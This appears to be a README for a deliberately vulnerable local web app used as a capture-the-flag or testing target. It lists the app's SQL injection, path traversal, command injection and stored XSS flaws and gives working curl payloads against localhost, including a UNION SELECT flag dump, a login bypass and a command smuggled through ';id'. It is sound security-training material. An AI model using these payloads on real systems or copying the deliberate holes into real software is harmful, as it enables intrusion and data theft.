# vulnerable-webapp

Minimal Python web application with intentionally vulnerable endpoints. It uses
only the Python standard library and the locally cached
`docker.io/library/python:3.12-slim` base image.

## Target

```text
http://127.0.0.1:18080/
```

## Endpoints

| Endpoint | Vulnerability |
|:--|:--|
| `POST /login` | SQL injection in the username/password query |
| `GET /search?q=` | SQL injection in the note search query |
| `GET /download?file=` | Path traversal |
| `GET /ping?host=` | Command injection via `shell=True` |
| `POST /comment` | Stored XSS in the comment list |

## Flags

The flag is available in two places inside the target:

- `/tmp/flag.txt` via path traversal
- the SQLite `secrets` table via SQL injection

The harness injects the flag as `DEMO_FLAG`.

## Examples

```bash
curl 'http://127.0.0.1:18080/download?file=../../tmp/flag.txt'

curl -s 'http://127.0.0.1:18080/search' \
  --get --data-urlencode "q=' UNION SELECT 1,flag,3 FROM secrets-- -"

curl -s -X POST 'http://127.0.0.1:18080/login' \
  --data-urlencode "username=admin'-- -" \
  --data-urlencode 'password=wrong'

curl -s 'http://127.0.0.1:18080/ping' \
  --get --data-urlencode 'host=127.0.0.1;id'
```

## Checks

```bash
./build/harness check vulnerable-webapp
```

Runs the path traversal, login SQLi, search SQLi and command injection probes.
